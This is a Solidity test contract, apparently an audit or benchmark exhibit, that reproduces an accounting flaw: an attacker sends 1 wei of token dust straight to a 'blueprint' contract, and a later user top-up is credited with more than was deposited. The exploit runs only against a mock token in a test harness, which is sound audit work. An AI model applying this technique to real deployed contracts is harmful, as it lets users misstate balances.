// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Setup: enable payment token and set create cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);

        // Attacker donates 1 wei of dust directly to the blueprint contract
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        // Legitimate victim performs a normal top-up
        uint256 amount = 100e18;
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), amount);

        // Harmful outcome: dust is credited to the caller (balance-based accounting)
        uint256 credited = blueprint.userTopUpMp(victim, address(mockToken));
        assertGt(credited, amount, "dust not credited to caller");
    }
}

